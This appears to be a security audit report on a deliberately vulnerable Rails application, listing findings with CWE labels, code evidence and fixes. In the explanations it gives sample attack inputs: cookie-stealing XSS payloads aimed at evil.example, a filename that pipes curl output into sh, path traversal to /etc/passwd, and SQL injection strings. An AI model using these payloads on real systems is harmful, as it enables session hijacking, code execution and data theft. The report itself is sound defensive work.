
## Dockerfile

### [LOW] Container runs as root due to missing USER directive
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The image never declares a non-root `USER`, so the Ruby application runs with UID 0. If the application is compromised (e.g., via a dependency vulnerability in `bundle install` packages or an application-level RCE), the attacker gets root privileges inside the container, making container escape and privilege escalation significantly easier. Mitigation: create a dedicated user (`RUN useradd app && chown -R app /myapp`) and add `USER app` after the setup steps.

_No other vulnerabilities found._

## app/controllers/admin_controller.rb

### [CRITICAL] Authorization bypass via `admin_id` parameter lets non-admins reach all admin actions
- **File**: `app/controllers/admin_controller.rb:3` / `:75-77`
- **CWE**: CWE-863 (Incorrect Authorization)
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The admin authorization check (`administrative`) is only invoked when `params[:admin_id] != "1"`. Any authenticated non-admin attacker can simply append `?admin_id=1` to the URL of any admin action (`update_user`, `delete_user`, `analytics`, `get_all_users`, `dashboard`) and the `administrative` filter is skipped entirely. This grants full attacker control over admin functionality: privilege escalation, deletion of arbitrary users, etc. Additionally, `get_user` is excluded from the auth check unconditionally (`except: [:get_user]`), so any user can enumerate arbitrary user records via `/admin/get_user?admin_id=<id>`, leaking account data (e.g., the `admin` flag and other user attributes) for all users.

### [CRITICAL] Mass assignment allows privilege escalation to admin
- **File**: `app/controllers/admin_controller.rb:39-45`
- **CWE**: CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: Request parameters are explicitly converted with `to_unsafe_h` (bypassing strong parameters) and passed straight to `user.update`. There is no allowlist, so an attacker can set any attribute, most critically `admin`, e.g. `POST /admin/update_user?admin_id=2&user[admin]=true`, granting themselves administrator rights. Combined with the `admin_id=1` authorization bypass above, a regular user can escalate to admin in a single request. Setting `password`/`password_confirmation` is also permitted, allowing account takeover of any user ID.

### [HIGH] SQL injection via user-controlled column names in analytics
- **File**: `app/controllers/admin_controller.rb:13` / `:17`
- **CWE**: CWE-89 (SQL Injection)
- **Evidence**:
```ruby
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
```
with
```ruby
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: The `field` parameter is a hash whose *keys* are fully attacker-controlled, joined into a raw comma-separated string and passed as the `fields` argument to `Analytics.hits_by_ip`. Since the caller treats these as a raw column list (the `nil` branch uses `"*"`), the model interpolates this string directly into the SELECT clause of the SQL query. An attacker can inject arbitrary SQL through a crafted hash key, e.g. `?field[1 FROM analytics; --]=x&ip=1.2.3.4`, enabling data exfiltration of the entire database (users, password hashes) or, depending on the DB adapter and configuration, stacked-query execution.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Authentication bypass via skipped authentication filter
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```ruby
skip_before_action :authenticated
```
- **Explanation**: The controller explicitly skips the global `authenticated` before_action, so every action in this API controller is publicly accessible without any session or token. Combined with the fact that the only remaining gate is the `mobile_request?` check — which merely inspects the `User-Agent` header (`request.user_agent =~ /ios|android/i`) and can be trivially spoofed by setting a header such as `User-Agent: android` — any anonymous attacker can invoke `show` and `index`. This exposes whatever data those actions return to unauthenticated users.

### [HIGH] Unsafe reflection with user-controlled class name leading to arbitrary data exposure
- **File**: `app/controllers/api/v1/mobile_controller.rb:10` (also line 17)
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code, 'Unsafe Reflection')
- **Evidence**:
```ruby
model = params[:class].classify.constantize
respond_with model.find(params[:id]).to_json
```
```ruby
model = params[:class].classify.constantize
respond_with model.all.to_json
```
- **Explanation**: The `class` parameter is fully attacker-controlled and passed to `classify.constantize`, which resolves any constant in the application (e.g., `User`, `AdminUser`, `Setting`, or any other constant). In `index`, `model.all.to_json` serializes and returns **every record** of any chosen model — e.g., `GET /api/v1/mobile?class=user` dumps the entire users table, and because authentication is skipped (line 3), this requires no credentials. The serialized JSON may also include sensitive columns (password hashes, tokens) depending on the models' serialization. In `show`, an attacker can read any arbitrary record by ID. Depending on the constants available in the application, instantiating arbitrary classes can also trigger unexpected initialization side effects. This is a broken-access-control / mass-data-exposure vulnerability; the class whitelist should be a hardcoded allowlist of permitted models, and authorization should be enforced.

### [MEDIUM] Broken object-level authorization (IDOR) on arbitrary model lookup
- **File**: `app/controllers/api/v1/mobile_controller.rb:11`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```ruby
respond_with model.find(params[:id]).to_json
```
- **Explanation**: `find(params[:id])` fetches any record by primary key with no ownership or authorization check, and the record is returned in full via `to_json`. An attacker can enumerate IDs (or use the `index` action) to read records belonging to other users. Because the controller skips authentication entirely, this effectively allows unauthenticated retrieval of any object of any reflected class.

## app/controllers/application_controller.rb

### [HIGH] CSRF protection disabled (protect_from_forgery commented out)
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
# Prevent CSRF attacks by raising an exception.
# For APIs, you may want to use :null_session instead.
#protect_from_forgery with: :exception
```
- **Explanation**: The global CSRF protection is commented out, so no authenticity token is verified on any state-changing request in the application. An attacker can craft a malicious page that silently submits a form (POST/PUT/DELETE) or triggers a GET state change to this application while the victim is authenticated. Since `current_user` is derived from cookies/session, the browser attaches the victim's credentials automatically, letting the attacker perform authenticated actions on the victim's behalf (e.g., change email/password, transfer funds in a finance app) without any token requirement.

### [HIGH] Authorization check does not halt request execution (broken access control)
- **File**: `app/controllers/application_controller.rb:34-38`
- **CWE**: CWE-862
- **Evidence**:
```
  def administrative
    if !is_admin?
     redirect_to root_url
   end
  end
```
- **Explanation**: `redirect_to` only sends a 302 response to the browser; it does not stop the rest of the action from executing in the controller unless the code calls `and return` / `redirect_to ... and return`. Any controller action using `before_action :administrative` (without `prepend`-style short-circuit or an explicit `return`) will still run its full logic — queries, writes, rendering — for non-admin users. An attacker can simply ignore the 302 redirect (e.g., with curl, Burp, or `curl -L`-less request) and receive/read the results of the action, achieving privilege escalation from regular user to admin functionality.

### [MEDIUM] No-op sanitizer enables CSS injection / XSS
- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79
- **Evidence**:
```
  def sanitize_font(css)
    css
  end
```
- **Explanation**: `sanitize_font` is exposed as a helper and is evidently intended to neutralize user-supplied CSS (font/style values), but it returns its input completely unmodified. Any view that renders user-controlled font/style data through this helper allows an attacker to inject arbitrary CSS or markup (e.g., breaking out of an attribute context with `"`/`>`, or using CSS constructs like `expression()`, `url(javascript:...)` in older engines, or exfiltration via background-image URLs), leading to stored XSS or data exfiltration from users viewing the attacker-crafted content.

## app/controllers/benefit_forms_controller.rb

### [HIGH] Arbitrary file read via path traversal in download
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: The `name` parameter is taken verbatim from user input and passed to `send_file` with no sanitization or validation against the intended `public/data` directory. An attacker can supply a relative path such as `name=../../../../../../etc/passwd` (or `config/credentials.yml.enc`, `config/database.yml`) and the controller will stream any file readable by the application process back to them. Since there is also no ownership/authorization check tying the requested file to `current_user`, even non-traversing paths allow any authenticated user to download other users' uploaded benefit documents (which may contain SSNs, IDs, medical info). Impact: large-scale disclosure of sensitive server files and cross-user data leakage.

### [HIGH] Unsafe constantization of user-controlled parameter
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code)
- **Evidence**:
```ruby
file = params[:type].constantize.new(path)
```
- **Explanation**: `params[:type]` is fully attacker-controlled and passed to `constantize`, which resolves an arbitrary Ruby class by name and instantiates it with the attacker-supplied `path` argument. An attacker can instantiate any loaded class (e.g. `File`, `FileUtils`, `IO`, `Gem::Package`, `Object`, or any application service class) with an arbitrary constructor argument. Depending on the classes available in the application and its dependencies, this can lead to arbitrary file read, file deletion, command execution, or denial of service, and it defeats the intended whitelist of file types entirely (e.g. `type=File` bypasses whatever wrapper `Benefits` provides).

### [MEDIUM] User-uploaded files stored in and served from the public web root
- **File**: `app/controllers/benefit_forms_controller.rb:70-71`
- **CWE**: CWE-552 (Files or Directories Accessible to External Parties)
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
@uploaded_files = Dir.glob("#{data_path}/*")
```
- **Explanation**: Uploaded benefit documents are stored under `public/data`, which in a default Rails deployment is served directly and statically by the web server without any authentication or authorization check. Any unauthenticated user who can guess or enumerate the file URL (e.g. `/data/<filename>`) can download other users' benefit documents directly, bypassing the controller entirely. Sensitive documents (PDFs of benefits forms, ID scans) should be stored outside the web root and streamed through an authorized controller action.

### [LOW] Reflected error message leaks exception details to end users
- **File**: `app/controllers/benefit_forms_controller.rb:60-61`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```ruby
rescue => e
  flash[:error] = "Failed to upload file: #{e.message}"
```
- **Explanation**: The raw exception message from the storage backend is displayed to the user via the flash message. Internal exception details (filesystem paths, backend error messages, class names) can aid an attacker in fingerprinting the server environment and refining attacks such as the path traversal in `download`. The message should be logged and a generic error shown instead.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization of attacker-controlled data with `Marshal.load`
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `user` parameter is fully attacker-controlled (this controller skips the `authenticated` before_action, so it is publicly reachable). `Marshal.load` on untrusted input allows an attacker to craft a serialized Ruby object whose `instance_eval`/`method_missing` hooks during unmarshalling execute arbitrary Ruby code — full remote code execution. Even without RCE, the attacker can deserialize a `User` object of their choosing with a tampered `id`, so the subsequent `user.password = params[:password]; user.save!` resets the password of *any* account without ever knowing a valid token.

### [CRITICAL] Predictable password reset token (unkeyed MD5 of user ID and email)
- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-640
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is just the user's sequential ID concatenated with an unkeyed MD5 hash of their email address. Both values are enumerable/guessable: IDs are sequential integers, and the MD5 of a known or guessed email is trivially computed (MD5 is not a one-way function for this purpose and there is no secret key). An attacker who knows a victim's email can compute the token offline (`"1-" + MD5("victim@example.com")`) and take over the account via `confirm_token` → `reset_password`, completely bypassing the password reset flow. Tokens should be cryptographically random (e.g., `SecureRandom.hex`), and the regex at line 53 even validates `[A-Z0-9]{32}`, confirming no entropy beyond the MD5. Additionally, tokens never expire and are not invalidated after use.

### [HIGH] Reflected XSS via `html_safe` on user-supplied email parameter
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The raw `params[:email]` value is interpolated into the flash message and explicitly marked `html_safe`, which disables Rails' output escaping. An attacker can craft a link such as `/password_resets/send_forgot_password?email=<script>document.location='https://evil.example/?c='+document.cookie</script>` and phish a victim into clicking it; the injected JavaScript executes in the application's origin, enabling session hijacking, credential theft, or defacement.

### [LOW] User account enumeration via differential responses
- **File**: `app/controllers/password_resets_controller.rb:32-37`
- **CWE**: CWE-204
- **Evidence**:
```ruby
if @user && password_reset_mailer(@user)
  flash[:success] = "Password reset email sent to #{params[:email]}"
  redirect_to :login
else
  flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
end
```
- **Explanation**: When the submitted email does not belong to an existing user, the response differs from the success path (error flash with no redirect vs. success flash with redirect). An attacker can script requests against a list of emails to enumerate which accounts exist in the application, facilitating credential stuffing or targeted attacks using the predictable reset token above.

## app/controllers/pay_controller.rb

### [HIGH] Insecure Direct Object Reference / Broken Access Control in `destroy`
- **File**: `app/controllers/pay_controller.rb:29-30`
- **CWE**: CWE-639
- **Evidence**:
```
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
```
- **Explanation**: The record is looked up solely by the attacker-controlled `params[:id]` with no scoping to `current_user` (e.g., `current_user.pay.find_by_id(...)`). Any authenticated user can delete another user's `Pay` record (which contains their direct-deposit bank details) by iterating over IDs. This is a classic IDOR with a destructive impact: an attacker can remove a victim's payment destination, e.g., to disrupt payroll or set up social-engineering follow-ups, and there is no audit trail tying the deletion to a legitimate owner action.

### [HIGH] Decryption Oracle — Arbitrary Ciphertext Decryption Endpoint
- **File**: `app/controllers/pay_controller.rb:38-42`
- **CWE**: CWE-200 (Exposure of Sensitive Information) / CWE-640
- **Evidence**:
```
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: The endpoint decrypts any value supplied in `params[:value_to_decrypt]` and returns the plaintext, with no verification that the ciphertext belongs to `current_user` and no authorization beyond the controller-level authentication (if any). If ciphertexts leak or are guessable/reusable (e.g., the same static key encrypts all users' bank account numbers, so a ciphertext observed in logs, exports, or another user's data decrypts identically), an attacker can use this endpoint as a general decryption oracle to recover other users' plaintext bank account numbers. Combined with the fact that `show` (line 24) returns the `pay` record via `as_json` (potentially including the encrypted `bank_account_num`), an attacker who can obtain another user's ciphertext — or any ciphertext of the shared key — can decrypt it here. Returning plaintext bank account numbers over JSON also risks logging/caching exposure.

## app/controllers/sessions_controller.rb

### [HIGH] Open Redirect via `url` parameter
- **File**: `app/controllers/sessions_controller.rb:12-26`
- **CWE**: CWE-601
- **Evidence**:
```ruby
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The `url` parameter is taken directly from user input and passed to `redirect_to` without any validation against a whitelist of allowed destinations. An attacker can craft a phishing link such as `https://victim-app.com/login?url=https://evil.example.com/phish` (also accepted in schemes like `//evil.example.com`). The victim sees the login form on the trusted domain; after submitting credentials, they are redirected to the attacker-controlled site, where a fake "session expired, please log in again" page can harvest credentials. This also makes the site usable for phishing lures that appear to originate from the trusted domain.

### [MEDIUM] Long-lived authentication token cookie without Secure attribute
- **File**: `app/controllers/sessions_controller.rb:21-22`
- **CWE**: CWE-614
- **Evidence**:
```ruby
if params[:remember_me]
  cookies.permanent[:auth_token] = user.auth_token
```
- **Explanation**: When "remember me" is used, the raw `auth_token` — a bearer credential that authenticates the user — is placed in a cookie marked `permanent` (20-year expiry) without explicitly setting `secure: true` or `httponly: true`. Because no `secure` flag is set, the token is transmitted in cleartext if the user ever hits the site over HTTP (e.g., an open network or an http:// link), allowing network attackers to steal it and impersonate the victim indefinitely. Since the token has effectively no expiration and is never rotated on logout from other devices (destroy only deletes the cookie, it does not regenerate `user.auth_token`), a stolen token cannot be invalidated by the victim — a single leak yields permanent account takeover until the token is manually regenerated server-side.

## app/controllers/tutorials_controller.rb

### [HIGH] ReDoS via regex with nested quantifiers on user-controlled input
- **File**: `app/controllers/tutorials_controller.rb:57-61`
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```
      # EXTREMELY VULNERABLE: Nested quantifiers (a+)+
      # This is the canonical ReDoS example
      username_pattern = /^(a+)+$/

      begin
        start_time = Time.now
        is_valid = username =~ username_pattern
```
- **Explanation**: The `redos_username` action applies the pattern `/^(a+)+$/` directly to attacker-controlled `params[:username]`. Nested quantifiers cause catastrophic backtracking on inputs like `"a"*40 + "!"`. Although Rails 8's `Regexp.timeout` (1s) prevents an indefinite hang, each request still burns a full second of CPU inside the regex engine. An unauthenticated attacker (see the `skip_before_action :authenticated` below) can flood this endpoint with concurrent requests to exhaust worker threads/processes, degrading or denying service to all users. The `rescue Regexp::TimeoutError` only caps per-request time; it does not prevent resource-exhaustion DoS.

### [MEDIUM] ReDoS via backtracking-prone email regex on user-controlled input
- **File**: `app/controllers/tutorials_controller.rb:23-27`
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```
    email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/

    begin
      start_time = Time.now
      is_valid = email =~ email_pattern
```
- **Explanation**: The `redos_email` action matches attacker-controlled `params[:email]` against a regex whose alternation `(([a-zA-Z0-9\-]+\.)+)` combined with the trailing group `([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$` forces backtracking on crafted inputs (e.g., a long dot-separated domain that fails at the end, like `"a@a." + "a"*30 + "." + "!"`). Each failing match can consume up to the 1-second regex timeout of CPU. Combined with the missing authentication on this controller, an attacker can amplify CPU consumption server-side and cause denial of service. The safe alternative (`URI::MailTo::EMAIL_REGEXP`, line 89) already exists in this same file and should be used instead.

### [MEDIUM] Authentication bypass — all controller actions skip authentication
- **File**: `app/controllers/tutorials_controller.rb:4`
- **CWE**: CWE-285 (Improper Authorization) / CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
  skip_before_action :has_info
  skip_before_action :authenticated
```
- **Explanation**: `skip_before_action :authenticated` exempts every action in this controller from the application-wide authentication check, making all endpoints (including the ReDoS-vulnerable `redos_email` and `redos_username` actions) reachable by unauthenticated attackers. This removes the access-control boundary that would otherwise limit who can invoke the CPU-intensive regex endpoints, turning them into an unauthenticated denial-of-service vector. The `skip_before_action` applies controller-wide (no `:only`/`:except` restrictions), so any future action added to this controller is also silently unauthenticated.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The value of `params[:user][:id]` is interpolated directly into the SQL WHERE clause. An attacker (even unauthenticated requests are blocked only by `authenticated`, but any logged-in user can do this) can submit e.g. `id: "' OR '1'='1"` to match the first user, or `id: "' UNION SELECT ... --"` to exfiltrate arbitrary data from the database (password digests, other users' data), or stack/boolean-based injection to modify or delete records depending on the DB adapter. This must use parameterization: `User.where(id: params[:user][:id])`.

### [HIGH] Broken access control — any user can update any other user's account (IDOR)
- **File**: `app/controllers/users_controller.rb:29-36`
- **CWE**: CWE-639 / CWE-862
- **Evidence**:
```
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
  if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
    user.password = params[:user][:password]
  end
```
- **Explanation**: The record to update is selected from an attacker-controlled `id` parameter with no check that it equals `current_user.id`. Any authenticated user can change another user's email, name, and — critically — **password** (the update never requires the current password). An attacker can set a victim's password, log in as that user, and take over the account, including admin accounts. The lookup should be scoped to `current_user` and password changes should require re-authentication.

### [HIGH] Mass assignment allows privilege escalation (`permit!` on signup)
- **File**: `app/controllers/users_controller.rb:49-51`
- **CWE**: CWE-915
- **Evidence**:
```
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` whitelists every parameter, so during registration an attacker can POST `user[admin]=true` (or any other sensitive attribute such as `role`, `bypass_flag`, etc., depending on the model) alongside the normal signup fields. Since `User.new(user_params)` passes everything to the model, the newly created user is saved with `admin` set, granting administrative privileges from the very first request. A strict allow-list must be used.

### [HIGH] Mass assignment of `admin` attribute in update
- **File**: `app/controllers/users_controller.rb:54-55`
- **CWE**: CWE-915
- **Evidence**:
```
def user_params_without_password
  params.require(:user).permit(:email, :admin, :first_name, :last_name)
end
```
- **Explanation**: The update permit-list explicitly includes `:admin`. Combined with the IDOR above, any authenticated user can send `user[admin]=true` to escalate themselves (or any account) to administrator. Even without the IDOR, a normal user updating their own "account settings" could self-escalate to admin. `admin` must never be permitted in a user-editable parameter list.

### [LOW] Weak feedback in JSON response enables oracle-free enumeration of valid IDs
- **File**: `app/controllers/users_controller.rb:37-40`
- **CWE**: CWE-204
- **Evidence**:
```
format.json { render json: {msg: message ? "success" : "false "} }
```
- **Explanation**: The JSON response distinguishes between a valid target ID (`"success"`/`"false "` after an attempted update) and an invalid one (redirect + `flash[:error]` on the HTML branch), letting an attacker reliably enumerate existing user IDs when probing the IDOR described above. This is a secondary weakness that facilitates exploitation of the access-control flaw.

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference — unauthorized access to other users' work information
- **File**: `app/controllers/work_info_controller.rb`:4
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```ruby
@user = User.find_by(id: params[:user_id])
if !(@user) || @user.admin
  flash[:error] = "Sorry, no user with that user id exists"
  redirect_to home_dashboard_index_path
end
```
- **Explanation**: The controller loads whatever user is named in the `user_id` request parameter and renders their work information without verifying that the record belongs to the currently authenticated user (there is no comparison against `current_user` and no role check). Any authenticated user can supply an arbitrary `user_id` and view the work info of any other user simply by enumerating IDs. The only restriction is that the target isn't an admin, which does nothing to enforce per-user authorization. Impact: unauthorized disclosure of other users' sensitive employment data (IDOR / broken access control).

## app/models/benefits.rb

### [HIGH] Arbitrary File Write via Path Traversal in Uploaded Filename
- **File**: `app/models/benefits.rb:6-8`
- **CWE**: CWE-22 (Path Traversal) / CWE-434 (Unrestricted File Upload)
- **Evidence**:
```ruby
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: `file.original_filename` comes from user input (multipart upload) and is interpolated directly into a filesystem path without sanitization. An attacker can submit a filename such as `../../../.bashrc`, `../../../../config/initializers/evil.rb`, or `../../../public/shell.php` to write arbitrary content to any path the application process can access. Since the write target is under `public/data` by default, uploaded content (e.g., a `.html` file with JavaScript) is also directly served by the web server, enabling stored XSS. Impact: remote code execution via overwriting Rails initializers, or persistent web shell placement.

### [CRITICAL] OS Command Injection in Backup Shell Command
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78 (OS Command Injection)
- **Evidence**:
```ruby
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: The user-controlled `original_filename` is interpolated unsanitized into a string passed to `system`, which invokes a shell. A filename such as `x; curl http://evil.sh | sh; #` or `` x`id` `` results in arbitrary command execution as the application user. Since `original_filename` is attacker-supplied in the multipart request, this gives direct unauthenticated (if the endpoint is) remote code execution. Even without shell metacharacters in the filename itself, `full_file_name` (derived from the same filename) is also injected into the command string. Fix: use `Array#shell_join`/`System` with argument arrays (`system("cp", src, dst)`) or `FileUtils.cp`, and sanitize the filename.

### [MEDIUM] Unrestricted Upload of User Files into Public Webroot
- **File**: `app/models/benefits.rb:5-8`
- **CWE**: CWE-434 (Unrestricted Upload of File with Dangerous Type)
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
...
f.write file.read
```
- **Explanation**: The model stores uploaded files verbatim, with no validation of content type, extension, or size, into `public/data`, which is directly served by the web server. An attacker can upload malicious content (HTML with scripts, SVG with embedded JS, or executables) and retrieve it at a predictable URL (`/data/<filename>`), leading to stored XSS against other users, malware hosting, or denial-of-service via large files exhausting disk.

## app/models/user.rb

### [HIGH] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:55` (and `app/models/user.rb:45`)
- **CWE**: CWE-916 (Failure to use salted, computationally expensive hash for passwords) / CWE-328 (Use of Weak Hash)
- **Evidence**:
```
def hash_password
  if will_save_change_to_password?
    self.password = Digest::MD5.hexdigest(self.password)
  end
end
```
- **Explanation**: The `before_save` callback stores passwords as plain unsalted MD5 digests, and `User.authenticate` compares against `Digest::MD5.hexdigest(password)`. MD5 is a broken, extremely fast hash that is not designed for password storage. An attacker who obtains the password database (via SQL injection, backup leak, etc.) can crack virtually all passwords within seconds using rainbow tables or GPU brute-forcing, since unsalted MD5 allows precomputation and identical passwords produce identical hashes. Passwords should be hashed with a slow, salted KDF such as `bcrypt`, `Argon2`, or `PBKDF2` (e.g., Rails' built-in `has_secure_password`).

### [LOW] Username/email enumeration via distinguishable authentication errors
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204 (Observable Response Discrepancy)
- **Evidence**:
```
raise "#{email} doesn't exist!" if !(user)
```
- **Explanation**: `User.authenticate` raises a different error depending on whether the account exists ("...doesn't exist!") versus a wrong password ("Incorrect Password!"). An attacker can script login attempts against arbitrary emails and confirm which ones are registered, enabling targeted credential-stuffing or phishing. Authentication should return a generic failure for both cases.

## app/models/work_info.rb

### [HIGH] Cleartext storage of sensitive data (SSN) — encryption callback disabled
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```
   5  #before_save :encrypt_ssn
```
- **Explanation**: The `before_save :encrypt_ssn` hook is commented out, so the `SSN` attribute is never encrypted and is persisted directly to the database in plaintext. The model even contains the encryption/decryption helpers (`encrypt_ssn`/`decrypt_ssn`) and a `last_four` masking helper, but the encryption path is never invoked on save. Anyone who gains read access to the database (SQL injection elsewhere, leaked DB backup, compromised DB credentials, exposed logs/seed data containing `SSN`) obtains every user's full Social Security Number. Re-enable the `before_save :encrypt_ssn` callback (or encrypt via `attr_encrypted`-style handling) so the plaintext value never reaches storage.

### [HIGH] Hardcoded cryptographic key used for SSN encryption
- **File**: `app/models/work_info.rb:29-32` (and used at lines 15, 24)
- **CWE**: CWE-321
- **Evidence**:
```
  29    def key
  30      raise "Key Missing" unless KEY.present?
  31      KEY
  32    end
```
- **Explanation**: The AES key is taken from a single global constant `KEY` shared by all records, rather than a per-user key or a key managed in a KMS/encrypted credentials store. Because the same hardcoded key is compiled into the application source/environment, anyone with source code access (repo leak, exposed `secrets.yml`, container image, CI logs) can decrypt every user's `encrypted_ssn`. Additionally, only the first 32 bytes (`key[0..31]`) are used, inviting silent truncation mistakes. Use Rails credentials/environment-provided secrets rotated per environment, or better, envelope encryption via a KMS, and never commit the key to the repository.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled `first_name`
- **File**: `app/views/layouts/shared/_header.html.erb`:47
- **CWE**: CWE-79
- **Evidence**:
```erb
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: The user's `first_name` attribute is rendered with `html_safe`, which marks the string as trusted and bypasses Rails' automatic HTML/ERB escaping. Because `first_name` is user-supplied (set at signup or via account settings), an attacker can store a payload such as `<script>document.location='https://evil.example/steal?c='+document.cookie</script>` or an `<img src=x onerror=...>` payload as their first name. The payload is then executed in the browser of every user who views any page that includes this shared header while the malicious account is logged in (and in the attacker's own session as well, enabling self-stored payloads). Since the header is rendered for all authenticated users on every page, a single malicious registration leads to persistent/stored XSS across the application, enabling session cookie theft, keylogging, and arbitrary actions on behalf of victims. The fix is to remove `.html_safe` and rely on default ERB escaping (`<%= current_user.first_name %>`).

## app/views/sessions/new.html.erb

### [HIGH] Reflected DOM-based XSS via `document.write` on URL hash
- **File**: `app/views/sessions/new.html.erb:84-89`
- **CWE**: CWE-79
- **Evidence**:
```erb
      var hashParam = location.hash.split("#")[1];
      if (hashParam) {
        var paramName = hashParam.split('=')[0];
        var paramValue = decodeURIComponent(hashParam.split('=')[1]);
        // VULNERABLE: Directly writing user input to DOM
        document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
```
- **Explanation**: The value of the URL fragment (`location.hash`) is fully attacker-controlled, decoded with `decodeURIComponent`, and passed unsanitized into `document.write()`, which parses it as HTML and injects it into the page. An attacker can craft a link such as `https://<host>/sessions/new#lang=<img src=x onerror=alert(document.cookie)>` and send it to a victim. Since the fragment is never sent to the server, this bypasses any server-side output encoding or CSP logging. When the victim opens the link, arbitrary JavaScript executes in the context of the application origin — the attacker can steal session cookies, capture the credentials the victim types into the login form (this is the login page), or perform actions on the victim's behalf.

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic salt and IV in source code
- **File**: `config/initializers/constants.rb:2-4`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: Secret cryptographic material used to protect access tokens (`ACCESS_TOKEN_SALT`) and a static initialization vector (`RG_IV`) are hardcoded in the source code. Anyone with access to the repository (developers, leaked repo, public exposure, CI logs, container images) obtains these values. With the salt known, an attacker can compute valid access-token hashes offline (e.g., precompute/guess token values), enabling authentication bypass or token forgery depending on how the salt is applied. A static IV additionally weakens any encryption it is used with, enabling pattern analysis and potential ciphertext recovery. Secrets must be injected at runtime (e.g., environment variables or a secrets manager), rotated, and never committed to version control.

## config/initializers/key.rb

### [LOW] Hardcoded cryptographic key in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-321
- **Evidence**:
```ruby
  KEY = "123456789101112123456789101112123456789101112"
```
